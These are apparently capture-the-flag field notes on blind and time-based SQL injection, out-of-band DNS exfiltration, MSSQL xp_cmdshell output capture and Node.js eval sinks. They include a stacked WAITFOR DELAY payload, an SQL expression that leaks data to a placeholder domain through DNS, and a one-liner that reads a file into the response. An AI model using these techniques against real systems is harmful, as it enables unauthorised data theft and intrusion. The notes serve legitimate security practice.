# Field Notes

## 1. An Error Response Is Not a Failure

In blind and time-based injection the HTTP body is always an error (a 500 "Could not generate QR code.", a generic message, a re-rendered form). It says nothing about whether the command ran. Measure the real signal instead: response time for time-based, a DNS or HTTP callback for OOB, or a side effect such as a file written or a row inserted. A payload that runs a command and then throws just loses the statusCode the handler needed; the command still executed.

---

## 2. Pick a DELAY That Beats Jitter

A too-short DELAY plus network latency causes bit-flips, one garbage character in an otherwise clean value. A false bit reads as true when a non-delayed request randomly exceeds the threshold.

- Raise DELAY to 2-3 seconds and threshold at around DELAY/2 so jitter cannot cross it.
- Vote (best-of-3) per bit on noisy paths.
- Re-probe only the suspicious character instead of re-running the whole dump.

---

## 3. SQL Trivia That Trips You Up

- select flag from flag is valid, a table and column can share a name.
- MSSQL has no LIMIT/OFFSET n, use TOP n or ORDER BY ... OFFSET n ROWS FETCH NEXT 1 ROWS ONLY.
- LEN() ignores trailing spaces, use DATALENGTH() if a value may end in whitespace, since undercounting truncates the per-char loop.
- WAITFOR DELAY and IF(...) need stacked queries, so confirm the sink allows the ; separator.

---

## 4. OOB DNS Empty-Label Bug

When splitting the exfil value into @A and @B 63-char labels, a short value leaves @B empty, so the hostname becomes <hex>..YOUR.DOMAIN. The empty label is invalid and no DNS request fires, which looks like a silent failure rather than a wrong answer. Guard it:

```sql
'\\'+@A+CASE WHEN @B='' THEN '' ELSE '.'+@B END+'.YOUR.DOMAIN\x.trc'
```

---

## 5. Validation Gates Before the Sink

A sink may only be reached after an earlier check passes. For example a captcha field validated with intval(input) before the raw string is concatenated into the vulnerable query. The payload then needs the correct value as a prefix plus a matching fresh token.

```
<correct_captcha_answer>';IF(1=1) WAITFOR DELAY '0:0:5';--
```

Confirm the happy path (valid captcha, CSRF or token) is satisfied, or the injectable query never runs.

---

## 6. Blind RCE Without a Shell

Once you have command execution but no output channel, capture xp_cmdshell output into a persistent real table (not a #temp or ##temp table, which die with the connection) and read it back through the oracle. If the injection sink runs where the HTTP response object is in scope (for example a server-side eval or new Function), skip the bit-by-bit dump and return the data directly, such as res.end(require('fs').readFileSync('/flag.txt')).

---

## 7. execFile Is Not a Shell

child_process.execFile("cmd", [arg]) runs the binary with no shell, so shell metacharacters in arg are inert. That is a file-read or arg-abuse primitive, not RCE. Hunt the real sink instead, such as an eval, new Function, exec/execSync, or a template string fed to a code evaluator. A commented-out or unrouted handler is a red herring.
